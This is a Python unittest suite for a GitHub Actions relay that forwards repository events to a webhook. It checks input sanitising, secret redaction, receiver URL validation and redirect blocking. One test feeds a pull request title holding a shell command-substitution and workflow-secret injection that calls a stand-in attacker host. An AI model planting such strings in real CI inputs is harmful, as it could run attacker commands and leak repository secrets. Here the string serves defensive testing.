import contextlib
import io
import json
import os
from pathlib import Path
import tempfile
import unittest
from unittest.mock import patch
import urllib.error

import generate_workflow
import relay

REPO = "otisli925-dotcom/wedding-template-studio"
ENV = {"GITOPS_WEBHOOK_URL": "https://approved.example/automations/webhook/abc-123", "GITOPS_WEBHOOK_TOKEN": "private-bearer", "GITOPS_WEBHOOK_HOST": "approved.example"}


def event(**values):
    return {"repository": {"full_name": REPO}, "sender": {"login": "contributor"}, **values}


class RelayTests(unittest.TestCase):
    def payload(self, data, name="pull_request_target"):
        return relay.build_payload(data, name, REPO, "123")

    def test_fork_payload_is_data_and_links_canonical(self):
        evil = '$(curl attacker.invalid); ${{ secrets.TOKEN }}' + "x" * 1000
        payload = self.payload(event(action="opened", number=7, pull_request={
            "number": 7, "title": evil, "body": "secret body", "html_url": "https://attacker.invalid",
            "head": {"ref": evil, "sha": "a" * 40, "repo": {"full_name": "attacker/fork"}}, "base": {"ref": "main"}}))
        self.assertEqual(payload["url"], f"https://github.com/{REPO}/pull/7")
        self.assertEqual(payload["event"], "pull_request")
        self.assertEqual(payload["sha"], "a" * 40)
        self.assertLessEqual(len(payload["title"]), 240)
        self.assertNotIn("body", json.dumps(payload))
        self.assertEqual(payload["delivery_id"], f"actions:{REPO}:123")
        self.assertTrue(all(not isinstance(v, (dict, list)) for v in payload.values()))

    def test_non_pr_comment_excluded_and_pr_comment_accepted(self):
        self.assertIsNone(self.payload(event(action="created", issue={"number": 5}), "issue_comment"))
        payload = self.payload(event(action="edited", issue={"number": 5, "title": "PR", "pull_request": {"url": "evil"}}, comment={"body": "do things", "id": 4}), "issue_comment")
        self.assertEqual(payload["pr_number"], 5)
        self.assertNotIn("do things", json.dumps(payload))

    def test_loop_filters_by_name_and_filename(self):
        for run in [{"name": "GitOps event relay"}, {"name": "Wedding updates to Feishu"},
                    {"name": "renamed", "path": ".github/workflows/gitops-event-relay.yml@main"},
                    {"name": "renamed", "path": ".github/workflows/wedding-feishu-notify.yml"}]:
            self.assertIsNone(self.payload(event(action="completed", workflow_run=run), "workflow_run"))
        result = self.payload(event(action="completed", workflow_run={"name": "Build", "id": 9, "status": "completed", "conclusion": "failure"}), "workflow_run")
        self.assertIn("failure", result["title"])
        self.assertEqual(result["url"], f"https://github.com/{REPO}/actions/runs/9")

    def test_repo_and_action_allowlist(self):
        for data, name, repo in [(event(), "push", "evil/repo"), (event(action="deleted"), "release", REPO), ({"repository": {"full_name": "evil/repo"}}, "push", REPO)]:
            with self.assertRaises(relay.RelayError):
                relay.build_payload(data, name, repo, "123")

    def test_all_urls_canonical_and_secret_values_scrubbed(self):
        with patch.dict(os.environ, ENV):
            payload = self.payload(event(action="published", release={"name": ENV["GITOPS_WEBHOOK_TOKEN"], "tag_name": "../../evil?x=1#frag", "html_url": "https://attacker.invalid"}), "release")
        self.assertEqual(payload["title"], "[redacted]")
        self.assertTrue(payload["url"].startswith(f"https://github.com/{REPO}/releases/tag/"))
        self.assertNotIn("?", payload["url"])
        self.assertNotIn("#", payload["url"])

    def test_receiver_validation(self):
        self.assertEqual(relay.receiver_config(ENV), (ENV["GITOPS_WEBHOOK_URL"], ENV["GITOPS_WEBHOOK_TOKEN"]))
        for bad in ["http://approved.example/automations/webhook/x", "https://attacker.invalid/automations/webhook/x", "https://approved.example@attacker.invalid/automations/webhook/x", "https://approved.example:444/automations/webhook/x", "https://approved.example/automations/webhook/x?secret=x", "https://approved.example/wrong"]:
            with self.assertRaises(relay.RelayError):
                relay.receiver_config({**ENV, "GITOPS_WEBHOOK_URL": bad})
        with self.assertRaises(relay.RelayError):
            relay.receiver_config({})
        self.assertIsNone(relay.NoRedirect().redirect_request(None, None, 302, "", {}, "https://evil.invalid"))

    def test_receiver_diagnostics_are_discrete_and_reveal_no_values(self):
        cases = [
            ({"GITOPS_WEBHOOK_URL": "http://approved.example/automations/webhook/private-id"}, "https_scheme_required"),
            ({"GITOPS_WEBHOOK_URL": "https://private-host.invalid/automations/webhook/private-id"}, "approved_hostname_mismatch"),
            ({"GITOPS_WEBHOOK_HOST": "https://private-host.invalid"}, "approved_hostname_format_invalid"),
            ({"GITOPS_WEBHOOK_URL": "https://approved.example/automations/webhook/private%3Aid"}, "path_form_disallowed"),
            ({"GITOPS_WEBHOOK_URL": "https://approved.example/automations/webhook/private-id?private-query"}, "query_or_fragment_disallowed"),
            ({"GITOPS_WEBHOOK_URL": "https://private-user@approved.example/automations/webhook/private-id"}, "userinfo_disallowed"),
            ({"GITOPS_WEBHOOK_URL": "https://approved.example:444/automations/webhook/private-id"}, "port_disallowed"),
            ({"GITOPS_WEBHOOK_URL": "https://approved.example:private-port/automations/webhook/private-id"}, "port_invalid"),
            ({"GITOPS_WEBHOOK_TOKEN": "private-token\n"}, "token_newline_disallowed"),
            ({"GITOPS_WEBHOOK_URL": "https://approved.example/automations/webhook/private-id\n"}, "url_control_character_disallowed"),
        ]
        for changes, code in cases:
            with self.subTest(code=code), self.assertRaises(relay.RelayError) as caught:
                relay.receiver_config({**ENV, **changes})
            message = str(caught.exception)
            self.assertIn(code, message)
            self.assertNotIn("private", message)
            self.assertNotIn("approved.example", message)
            self.assertNotIn("https://", message)
            self.assertNotIn(ENV["GITOPS_WEBHOOK_TOKEN"], message)

    def test_delivery_headers_stable_bounded_and_no_response_logging(self):
        payload = self.payload(event(), "workflow_dispatch")
        class Response:
            status = 200
            def __enter__(self): return self
            def __exit__(self, *args): pass
            def read(self, size):
                self.size = size
                return b"private-server-message"
        response = Response()
        class Opener:
            def open(self, request, timeout):
                self.request, self.timeout = request, timeout
                return response
        opener = Opener()
        output = io.StringIO()
        with contextlib.redirect_stdout(output):
            relay.deliver(payload, ENV, opener)
        self.assertEqual(response.size, 4097)
        self.assertEqual(opener.request.get_header("Authorization"), "Bearer private-bearer")
        self.assertEqual(opener.request.get_header("X-github-delivery"), f"actions:{REPO}:123")
        self.assertEqual(opener.timeout, 30)
        self.assertIn("Feishu delivery is not verified", output.getvalue())
        self.assertNotIn("private-server-message", output.getvalue())

    def test_errors_redacted_and_no_automatic_retry(self):
        class Opener:
            count = 0
            def open(self, *args, **kwargs):
                self.count += 1
                raise urllib.error.URLError(ENV["GITOPS_WEBHOOK_URL"] + ENV["GITOPS_WEBHOOK_TOKEN"])
        opener = Opener()
        with self.assertRaises(relay.RelayError) as caught:
            relay.deliver(self.payload(event(), "workflow_dispatch"), ENV, opener)
        self.assertEqual(opener.count, 1)
        self.assertNotIn(ENV["GITOPS_WEBHOOK_URL"], str(caught.exception))
        self.assertNotIn(ENV["GITOPS_WEBHOOK_TOKEN"], str(caught.exception))

    def test_missing_credentials_main_fails_clearly_without_event_text(self):
        with tempfile.TemporaryDirectory() as directory:
            path = Path(directory) / "event.json"
            path.write_text(json.dumps(event()))
            output = io.StringIO()
            env = {"GITHUB_EVENT_PATH": str(path), "GITHUB_EVENT_NAME": "workflow_dispatch",
                   "GITHUB_REPOSITORY": REPO, "GITHUB_RUN_ID": "123"}
            with patch.dict(os.environ, env, clear=True), contextlib.redirect_stderr(output):
                self.assertEqual(relay.main(), 1)
            self.assertIn("missing", output.getvalue())
            self.assertNotIn("https://", output.getvalue())

    def test_provider_selects_exact_route_and_never_falls_back(self):
        openbot = {**ENV, "GITOPS_PROVIDER": "openbot", "OPENBOT_GITOPS_WEBHOOK_URL": "https://wave.sh.cn/openbot-gitops/relay", "OPENBOT_GITOPS_WEBHOOK_TOKEN": "private-openbot-token"}
        self.assertEqual(relay.receiver_config(openbot), (openbot["OPENBOT_GITOPS_WEBHOOK_URL"], "private-openbot-token"))
        self.assertEqual(relay.receiver_config({**openbot, "GITOPS_PROVIDER": "grok"}), (ENV["GITOPS_WEBHOOK_URL"], ENV["GITOPS_WEBHOOK_TOKEN"]))
        self.assertEqual(relay.receiver_config({**openbot, "GITOPS_PROVIDER": ""}), (ENV["GITOPS_WEBHOOK_URL"], ENV["GITOPS_WEBHOOK_TOKEN"]))
        for missing in ["OPENBOT_GITOPS_WEBHOOK_URL", "OPENBOT_GITOPS_WEBHOOK_TOKEN"]:
            broken = {**openbot, missing: ""}
            with self.assertRaises(relay.RelayError) as caught:
                relay.receiver_config(broken)
            self.assertIn("missing", str(caught.exception))
        with self.assertRaisesRegex(relay.RelayError, "unknown_provider"):
            relay.receiver_config({**openbot, "GITOPS_PROVIDER": "private-unknown-provider"})

    def test_openbot_rejects_other_host_or_route_and_safe_errors(self):
        openbot = {**ENV, "GITOPS_PROVIDER": "openbot", "OPENBOT_GITOPS_WEBHOOK_URL": "https://wave.sh.cn/openbot-gitops/relay", "OPENBOT_GITOPS_WEBHOOK_TOKEN": "private-openbot-token"}
        for url in ["http://wave.sh.cn/openbot-gitops/relay", "https://private.invalid/openbot-gitops/relay", "https://wave.sh.cn/automations/webhook/private-id", "https://wave.sh.cn/openbot-gitops/relay/", "https://wave.sh.cn/openbot-gitops/relay?private-query", "https://private-user@wave.sh.cn/openbot-gitops/relay", "https://wave.sh.cn:444/openbot-gitops/relay"]:
            with self.assertRaises(relay.RelayError) as caught:
                relay.receiver_config({**openbot, "OPENBOT_GITOPS_WEBHOOK_URL": url})
            message = str(caught.exception)
            self.assertNotIn("private", message)
            self.assertNotIn("wave.sh.cn", message)
            self.assertNotIn("https://", message)
        with patch.dict(os.environ, openbot):
            self.assertEqual(relay.text("key=" + openbot["OPENBOT_GITOPS_WEBHOOK_TOKEN"]), "key=[redacted]")
            self.assertEqual(relay.text(openbot["OPENBOT_GITOPS_WEBHOOK_URL"]), "[redacted]")

    def test_openbot_delivery_uses_selected_credentials_only(self):
        openbot = {**ENV, "GITOPS_PROVIDER": "openbot", "OPENBOT_GITOPS_WEBHOOK_URL": "https://wave.sh.cn/openbot-gitops/relay", "OPENBOT_GITOPS_WEBHOOK_TOKEN": "private-openbot-token"}
        class Response:
            status = 200
            def __enter__(self): return self
            def __exit__(self, *args): pass
            def read(self, size): return b'{}'
        class Opener:
            def open(self, request, timeout):
                self.request = request
                return Response()
        opener = Opener()
        output = io.StringIO()
        with contextlib.redirect_stdout(output):
            relay.deliver(self.payload(event(), "workflow_dispatch"), openbot, opener)
        self.assertEqual(opener.request.full_url, openbot["OPENBOT_GITOPS_WEBHOOK_URL"])
        self.assertEqual(opener.request.get_header("Authorization"), "Bearer private-openbot-token")
        self.assertNotIn("private", output.getvalue())
        self.assertNotIn("wave.sh.cn", output.getvalue())

    def test_generated_workflow_matches_tested_source(self):
        workflow = Path(__file__).with_name("gitops-event-relay.yml").read_text()
        self.assertEqual(workflow, generate_workflow.generate())
        self.assertIn("permissions: {}", workflow)
        self.assertNotIn("uses:", workflow)
        self.assertNotIn("schedule:", workflow)
        self.assertIn("GITOPS_PROVIDER: ${{ vars.GITOPS_PROVIDER || 'grok' }}", workflow)
        self.assertIn("OPENBOT_GITOPS_WEBHOOK_URL: ${{ secrets.OPENBOT_GITOPS_WEBHOOK_URL }}", workflow)
        self.assertIn("OPENBOT_GITOPS_WEBHOOK_TOKEN: ${{ secrets.OPENBOT_GITOPS_WEBHOOK_TOKEN }}", workflow)
        self.assertNotIn("&& secrets.", workflow)
        inline = workflow.split("        run: |\n", 1)[1]
        source = "\n".join(line[10:] if line.startswith("          ") else line for line in inline.splitlines()) + "\n"
        self.assertEqual(source, Path(relay.__file__).read_text())
        compile(source, "inline-relay", "exec")


if __name__ == "__main__":
    unittest.main()
